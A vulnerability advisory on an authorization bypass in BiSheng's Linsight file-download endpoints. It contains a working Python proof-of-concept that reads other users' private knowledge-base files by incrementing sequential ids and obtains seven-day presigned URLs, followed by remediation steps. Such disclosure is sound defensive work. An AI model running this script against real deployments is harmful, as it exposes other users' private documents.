# BiSheng v2.6.0-fix2 Linsight file download IDOR (CWE-639, CVSS 6.5)

## Summary

BiSheng v2.6.0-fix2 provides Linsight workbench download endpoints (/api/v1/linsight/workbench/batch-download-files, /api/v1/linsight/workbench/file_download, and /api/v1/linsight/workbench/download-md-to-pdf-or-docx) that fetch a caller-supplied MinIO object path without verifying that the object belongs to the caller. Any authenticated user, including an ordinary self-registered account, can pass another user's object key; knowledge-base objects use predictable original/{file_id}.{ext}, partitions/{file_id}.json, and preview/{file_id}.{ext} names derived from a sequential integer id, so the attacker can enumerate and read other users' knowledge-base source documents and layout/bbox data; Linsight workspace outputs (stored under linsight/{chat_id}/{file_id}.{ext}, where the middle segment is a UUID) and other bucket objects are readable when their object path is known, and a seven-day presigned URL can be obtained for any readable object, even though the normal knowledge APIs return 403 for the same user and the same private knowledge base. Reading an existing object requires only a valid login and a known or guessable object key, with no LLM or embedding model involved; anonymous requests are rejected with 401.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Component: Linsight workbench download endpoints /api/v1/linsight/workbench/batch-download-files, /api/v1/linsight/workbench/file_download, and /api/v1/linsight/workbench/download-md-to-pdf-or-docx
CWE: CWE-639 (primary)

ROOT CAUSE

The Linsight router is mounted inside the authenticated /api/v1 application:

    src/backend/bisheng/api/router.py:47
      router = APIRouter(prefix='/api/v1', )

    src/backend/bisheng/api/router.py:72
      router.include_router(linsight_router)

    src/backend/bisheng/linsight/api/router.py:6
      router = APIRouter(prefix="/linsight", tags=["Inspiration"])

The batch download route requires only that a user is logged in; it adds no object-level authorization dependency:

    src/backend/bisheng/linsight/api/endpoints/linsight.py:656-661
      @router.post("/workbench/batch-download-files", summary="Batch Download Task Files")
      async def batch_download_files(
          zip_name: str = Body(..., description="Package name"),
          file_info_list: list[DownloadFilesSchema] = Body(..., description="File Information List"),
          login_user: UserPayload = Depends(UserPayload.get_login_user),
      ):

The request schema accepts an arbitrary object path:

    src/backend/bisheng/linsight/domain/schemas/linsight_schema.py:71-73
      class DownloadFilesSchema(BaseModel):
          file_name: str = Field(..., description="File Name")
          file_url: str = Field(..., description="File download link")

The route passes the caller-controlled list straight to the implementation (linsight.py:672), and the implementation strips the bucket prefix and reads the named object with no user, session, space, or prefix check:

    src/backend/bisheng/linsight/domain/services/workbench_impl.py:1495-1505
      async def download_file(cls, file_info: DownloadFilesSchema) -> tuple[str, bytes]:
          """Download individual files"""

          minio_client = await get_minio_storage()

          object_name = file_info.file_url
          object_name = object_name.replace(f"/{minio_client.bucket}/", "")
          try:
              bytes_io = BytesIO()

              file_byte = await minio_client.get_object(bucket_name=minio_client.bucket, object_name=object_name)

The storage read is a plain object fetch. Its only special case is a multi-tenant root-prefix retry for Child callers, which is not an authorization decision:

    src/backend/bisheng/core/storage/minio/minio_storage.py:430-439
      def get_object_sync(self, bucket_name: str | None = None, object_name: str = None) -> bytes | None:
          if bucket_name is None:
              bucket_name = self.bucket
          if object_name is None:
              raise ValueError("get_object_sync: object_name must be provided")
          try:
              response = self.minio_client_sync.get_object(bucket_name, object_name)

The presign route has the same gap. It checks that the session-version row belongs to the caller, but never checks that the supplied object belongs to that session:

    src/backend/bisheng/linsight/api/endpoints/linsight.py:135-159
      session_version_model = await LinsightSessionVersionDao.get_by_id(session_version_id)
      if not session_version_model:
          raise NotFoundError()

      # judge permission
      if session_version_model.user_id != login_user.user_id and not login_user.is_admin():
          ...
          if not (shared_to_session or shared_to_version):
              raise UnAuthorizedError()

      minio_client = await get_minio_storage()
      file_url = file_url.lstrip("/")
      if file_url.startswith(minio_client.bucket):
          file_url = file_url[len(minio_client.bucket) + 1 :]
      file_share_url = await minio_client.get_share_link(file_url)
      return resp_200(data={"file_path": file_share_url})

get_share_link signs a presigned GET whose default lifetime is seven days (src/backend/bisheng/core/storage/minio/minio_storage.py:578).

Object keys are predictable. Knowledge-base source files are stored as original/{file_id}.{ext}, layout/bbox data as partitions/{file_id}.json, and previews as preview/{file_id}.{ext}:

    src/backend/bisheng/knowledge/domain/services/knowledge_utils.py:154-157
      def get_knowledge_file_object_name(cls, file_id: int, file_name: str) -> str:
          """Get Knowledge Base Source Files atminioStorage Path for"""
          file_ext = file_name.split(".")[-1]
          return f"original/{file_id}.{file_ext}"

    src/backend/bisheng/knowledge/domain/services/knowledge_utils.py:171-173
      def get_knowledge_bbox_file_object_name(cls, file_id: int | str) -> str:
          """Get the corresponding knowledge base filebboxFiles inminioStorage Path for"""
          return f"partitions/{file_id}.json"

file_id is the auto-increment primary key of the knowledge-file row, so the key space is an integer sequence that can be walked without any database access.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The endpoint requires authentication, so this is expected behavior." Authentication is not object-level authorization. Any self-registered account passes: registration is enabled by default (src/backend/bisheng/initdb_config.yaml:72 enable_registration: true) and /api/v1/user/regist requires no authentication. We performed the read with an ordinary role (role_id=2) account created through the normal registration flow.
- "file_url is a server-issued opaque reference, so the client cannot forge it." It is a raw storage path, not a capability. The client controls every byte of it, and the server strips only the bucket prefix before fetching. We changed the numeric id inside original/{id}.txt and the server returned a different user's object.
- "The permission check in file_download prevents reading foreign objects." That check binds the session-version row to the caller; it never binds the requested object to that row. Supplying the caller's own session_version_id together with a victim object path returned a presigned URL and the exact victim bytes. A foreign session_version_id correctly returned a business 403, which confirms the check runs but is scoped to the wrong resource.
- "The object store cannot be enumerated without credentials." The server performs the fetch, so the attacker needs no object-store credentials. The bucket is the shipped default public bucket (src/backend/bisheng/core/config/settings.py:135-138, public_bucket default "bisheng"; src/backend/bisheng/core/storage/minio/minio_storage.py:203, self.bucket = minio_config.public_bucket), and the knowledge-base keys are the application's own (src/backend/bisheng/knowledge/domain/services/knowledge_utils.py:157 original/{file_id}.{ext}, :173 partitions/{file_id}.json); original/{id}.{ext} and partitions/{id}.json expose a sequential integer. The shipped bucket policy grants anonymous read only on knowledge/images/* and tmp/images/* (minio_storage.py:243-244), so it is the server-side fetch, not direct anonymous access, that makes original/, partitions/, and preview/ reachable.
- "The caller could already read these documents through the normal knowledge APIs." The same ordinary user received business status 403 ("No permission to operate") from /api/v1/knowledge/file_list/{knowledge_id} and from /api/v2/filelib/file/list, and the v2 knowledge-base listing returned zero rows and did not expose the private knowledge base; the Linsight download endpoints nevertheless returned the exact object bytes. This is an access-control bypass, not a different view of permitted data.
- "This requires an administrator, a special tenant, or a forged token." No. The account was self-registered with role_id=2. The read was reproduced with a genuine password-login token and independently with a second ordinary account; no elevated role or special tenant is required. A forged default-secret JWT was used only as a convenience in the primary run, not as a prerequisite.
- "The conversion endpoint is a separate, harmless feature." download-md-to-pdf-or-docx calls the same download_file helper and converted a victim object into a valid 37010-byte DOCX, so it is an additional read path over the same missing check.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment. The shipped compose publishes the backend on 7860 and the frontend on 3001 (docker/docker-compose.yml:84 image dataelement/bisheng-backend:v2.6.0-fix, :86 "7860:7860"; :159 image dataelement/bisheng-frontend:v2.6.0-fix, :161 "3001:3001").
  - A valid login for an ordinary account. Self-registration is enabled by default (src/backend/bisheng/initdb_config.yaml:72) and /api/v1/user/regist requires no authentication. The script sends the account's session cookie as access_token_cookie; anonymous requests to the same endpoint return 401, so authentication is required but object authorization is not enforced.
  - The object key of a test victim object, for example original/<file_id>.txt, created by a second account. Knowledge-file ids are sequential, so an adjacent id can be derived without a database lookup. In our verification the victim knowledge base was id 60 (marked private, owner user 1) and the two victim files were id 69 and 70 (original/69.txt, original/70.txt).
  - Optional: the id of a Linsight session version owned by the caller, needed only for the presigned-URL case. The caller can create one through the normal Linsight workbench.
  - No LLM and no embedding model are needed to read an object that already exists. The script does not create a knowledge base.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose's default backend image tag is v2.6.0-fix (docker/docker-compose.yml:84), so pin or override the image to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_ACCESS_TOKEN=<access_token_cookie value of a normal account>
    export BISHENG_VICTIM_OBJECT=original/69.txt
    export BISHENG_EXPECTED_CONTENT=<exact marker text stored in that object>
    export BISHENG_SESSION_VERSION_ID=<optional, caller-owned session version id>
    (Windows: use set NAME=value in cmd, or $env:NAME="value" in PowerShell. The script defaults BISHENG_BASE to http://127.0.0.1:7860 and the victim object to original/69.txt; both can be omitted on a local deployment.)

Save the following as poc_bisheng_linsight_idor.py, then run:
    python3 poc_bisheng_linsight_idor.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 Linsight file download IDOR (CWE-639, CVSS 6.5)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import io
import json
import os
import re
import secrets
import sys
import urllib.error
import urllib.request
import zipfile

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
FRONTEND = os.environ.get("BISHENG_FRONTEND", "http://127.0.0.1:3001").rstrip("/")
TOKEN = os.environ.get("BISHENG_ACCESS_TOKEN", "")
BUCKET = os.environ.get("BISHENG_BUCKET", "bisheng")
VICTIM = os.environ.get("BISHENG_VICTIM_OBJECT", "original/69.txt")
SESSION_VERSION = os.environ.get("BISHENG_SESSION_VERSION_ID", "")
EXPECTED = os.environ.get("BISHENG_EXPECTED_CONTENT", "")
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
COOKIE_NAME = "access_token_cookie"


def call(method, path, body=None, authenticated=True, base=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    request = urllib.request.Request((base or BASE) + path, data=data, method=method)
    request.add_header("Content-Type", "application/json")
    if authenticated and TOKEN:
        request.add_header("Cookie", COOKIE_NAME + "=" + TOKEN)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers.get("Content-Type", ""), exc.read()


def envelope(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def batch_download(object_name, member_name):
    body = {
        "zip_name": MARKER + "_" + member_name.replace(".", "_"),
        "file_info_list": [{"file_url": "/" + BUCKET + "/" + object_name, "file_name": member_name}],
    }
    status, content_type, raw = call("POST", "/api/v1/linsight/workbench/batch-download-files", body)
    data = b""
    names = []
    if status == 200 and "zip" in (content_type or ""):
        try:
            archive = zipfile.ZipFile(io.BytesIO(raw))
            names = archive.namelist()
            if names:
                data = archive.read(names[0])
        except Exception as exc:
            print("    zip parse failed: %r" % (exc,))
    return status, content_type, names, data, raw


def main():
    print("[*] target %s, victim object %s" % (BASE, VICTIM))
    if not TOKEN:
        print("[!] set BISHENG_ACCESS_TOKEN to the access_token_cookie value of a normal account")
        return 2

    # Case A: batch-download a victim object with the caller's own login.
    status, content_type, names, data, raw = batch_download(VICTIM, "a.txt")
    print("[*] A batch-download: HTTP %s content-type %s zip members %s" % (status, content_type, names))
    print("    content bytes %s snippet %r" % (len(data), data[:80]))
    if EXPECTED:
        print("    exact match against BISHENG_EXPECTED_CONTENT: %s"
              % (data.decode("utf-8", "replace") == EXPECTED))

    # Case B: derive and read the adjacent numeric file id (id + 1).
    match = re.match(r"^original/(\d+)(\.[A-Za-z0-9]+)$", VICTIM)
    if match:
        next_object = "original/%d%s" % (int(match.group(1)) + 1, match.group(2))
        status, content_type, names, data, raw = batch_download(next_object, "b.txt")
        print("[*] B enumerate %s: HTTP %s zip members %s content bytes %s"
              % (next_object, status, names, len(data)))
        print("    content snippet %r" % (data[:80],))

    # Case C: presign the victim object with a session version owned by the caller.
    if SESSION_VERSION:
        body = {"file_url": "/" + BUCKET + "/" + VICTIM,
                "session_version_id": SESSION_VERSION}
        status, content_type, raw = call("POST", "/api/v1/linsight/workbench/file_download", body)
        parsed = envelope(raw)
        file_path = (parsed.get("data") or {}).get("file_path") or ""
        print("[*] C file_download: HTTP %s status_code %s" % (status, parsed.get("status_code")))
        print("    presigned path %s" % file_path[:120])
        if file_path.startswith("/" + BUCKET + "/") and "X-Amz-Signature=" in file_path:
            dl_status, dl_type, dl_raw = call("GET", file_path, authenticated=False, base=FRONTEND)
            print("[*]    presigned GET: HTTP %s bytes %s snippet %r"
                  % (dl_status, len(dl_raw), dl_raw[:80]))
    else:
        print("[*] C skipped: set BISHENG_SESSION_VERSION_ID to a session version owned by your account")

    # Case D: negative control, a nonexistent object.
    status, content_type, names, data, raw = batch_download("original/999999999.txt", "none.txt")
    parsed = envelope(raw)
    print("[*] D nonexistent object: HTTP %s status_code %s body %s"
          % (status, parsed.get("status_code"), raw.decode("utf-8", "replace")[:160]))

    # Case E: anonymous control must be rejected.
    body = {"zip_name": MARKER + "_anon",
            "file_info_list": [{"file_url": "/" + BUCKET + "/" + VICTIM, "file_name": "x.txt"}]}
    status, content_type, raw = call("POST", "/api/v1/linsight/workbench/batch-download-files",
                                     body, authenticated=False)
    print("[*] E anonymous: HTTP %s body %s" % (status, raw.decode("utf-8", "replace")[:120]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Expected result (dynamic run on 2026-11-22, ordinary attacker account, victim objects owned by another user):
  - A returns HTTP 200 with content-type application/zip; the zip has one member (a.txt) whose bytes exactly equal the marker stored in the victim object. The attacker account (user_id 52, role_id 2) reads original/69.txt owned by user 1 and belonging to private knowledge base 60.
  - B downloads original/70.txt, derived by incrementing the file id, and its bytes exactly equal the second marker. This proves sequential-id enumeration without any database access.
  - C returns a presigned path of the form /bisheng/original/69.txt?X-Amz-Algorithm=...&X-Amz-Expires=604800... (seven days). An unauthenticated GET through the frontend nginx on 3001 returned HTTP 200 and the exact victim bytes.
  - D returns business status 10003 "Resource download failed" (no zip).
  - E returns HTTP 401 for an anonymous request.
  - The same user received business status 403 "No permission to operate" from the normal knowledge APIs for the same private knowledge base, while the Linsight endpoints returned the bytes.
  - An independent rerun with a second ordinary account (user_id 54) and knowledge base 62 / files 73 and 74 reproduced cases A, B, C, D and E, including the id+1 derivation, and restored the baseline afterwards.
  - The optional conversion endpoint returned HTTP 200 with a 37010-byte DOCX (magic PK) for the victim object.

Cleanup: The script is read-only: it creates no server-side rows and writes no objects. Set BISHENG_EXPECTED_CONTENT only to the marker you stored in your own test object. If you created victim knowledge bases or files for the test, delete them afterwards through the normal knowledge API (or SQL) and remove the corresponding MinIO objects; our verification restored the database row counts, FGA tuples, MinIO contents, Redis keys and audit rows to the pre-run baseline.

## Impact

Vulnerability class: authorization bypass through a user-controlled key (CWE-639), an object-level access-control failure on the Linsight workbench download endpoints.

Who is affected: multi-user BiSheng deployments that expose the Linsight workbench and allow ordinary accounts. Self-registration is enabled by default (src/backend/bisheng/initdb_config.yaml:72), so on such deployments any visitor can obtain the low-privilege account needed for the attack. The risk is highest where private knowledge bases and workspace data share the public object bucket, which is the shipped single-bucket layout: the default public bucket is "bisheng" (src/backend/bisheng/core/config/settings.py:135-138), every MinioStorage instance binds self.bucket to it (src/backend/bisheng/core/storage/minio/minio_storage.py:203), and both knowledge-base objects (src/backend/bisheng/knowledge/domain/services/knowledge_utils.py:157, :173) and Linsight workspace outputs (src/backend/bisheng/linsight/domain/services/workbench_impl.py:461-462, :519-520) are written to that same bucket.

Attacker capabilities:
  - Read another user's knowledge-base source documents (original/{file_id}.{ext}), preview files (preview/{file_id}.{ext}), and layout/bbox data (partitions/{file_id}.json), which reconstructs document text.
  - Enumerate sequential integer file ids and walk the key space; a second object was read by simply incrementing the first id.
  - Read Linsight workspace outputs and other objects in the public bucket by supplying their object path.
  - Obtain seven-day presigned URLs for arbitrary objects (file_download with the caller's own session version), suitable for redistribution or persistent access.
  - Convert arbitrary UTF-8-decodable objects to DOCX or PDF through download-md-to-pdf-or-docx.
  - Do all of this while the normal knowledge APIs deny the same user access with business status 403, demonstrating a bypass rather than permitted visibility.
  - Cross-user reads were verified dynamically. Cross-tenant reads follow the same mechanism in deployments where tenants share one bucket prefix; that variant was not dynamically exercised.

CVSS 3.1: 6.5 (Medium) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N
  AV:N  the workbench endpoints are reached over the network (backend 7860, frontend 3001)
  AC:L  the object key is supplied by the client and knowledge-file ids are a sequential integer; no special conditions or race are needed
  PR:L  any authenticated user qualifies; self-registration is on by default, so a low-privilege account is trivial to obtain
  UI:N  no other user interaction is required
  S:U   the download API and the object store it reads are part of the same application security scope
  C:H   arbitrary objects in the public bucket are readable, including private knowledge-base documents and workspace outputs
  I:N   the endpoints are read-only; no modification was demonstrated
  A:N   no availability impact

Alternative scoring:
  - If the object store is treated as a separate security scope from the download API, S:C gives CVSS 3.1 7.7 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N).
  - If the target object key is treated as a secret that must be learned out of band, AC:H gives CVSS 3.1 5.3 (Medium) (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:N/A:N); the sequential original/{id}.{ext} naming makes AC:L the primary, because we enumerated id+1.
  - If only an administrator could reach the endpoint, PR:H gives CVSS 3.1 4.9 (Medium) (CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:N/A:N); ordinary self-registered accounts work, so PR:L is primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified; v3.0.2 (known at the time of this report) was not dynamically tested (static comparison shows the batch-download route still calls the same implementation); later 3.x releases were not tested either. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Medium` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| **Score** | `6.5` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.00)(1-0.00) = 0.560000; Impact (S:U) = 6.42 x 0.560000 = 3.595200; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(3.595200 + 2.835255) = 6.5.

## Remediation

1. Enforce object-level authorization in the service layer: resolve the supplied object to a knowledge-file, session-version, or workspace row and verify that the authenticated caller owns it or has an explicit share. Do not rely on the endpoint dependency alone.
2. Stop accepting raw object paths from clients. Accept server-side resource identifiers and let the server derive the storage key after the ownership check.
3. In file_download, validate that file_url belongs to the referenced session_version (and its user/tenant), not merely that the session_version belongs to the caller.
4. Apply the same check to download-md-to-pdf-or-docx, which reuses the same download helper.
5. Enforce a per-tenant storage prefix for user-facing reads and reject keys outside the caller's prefix in the storage wrapper.
6. Restrict the public bucket so that object names alone are never sufficient to read a document, and audit the download endpoints for cross-user access.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-639 | Authorization Bypass Through User-Controlled Key | Primary weakness: the root cause described in Details. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-22 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-27 | Reported privately to the vendor (GitHub Security Advisory GHSA-h3cg-ccjq-4g38) |
| 2026-12-12 | This advisory prepared for publication (vendor's 10-business-day response window expired 2026-12-11 with no response) |
| TODO | Reported to the vendor (public GitHub issue [#NNN](<issue URL>)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
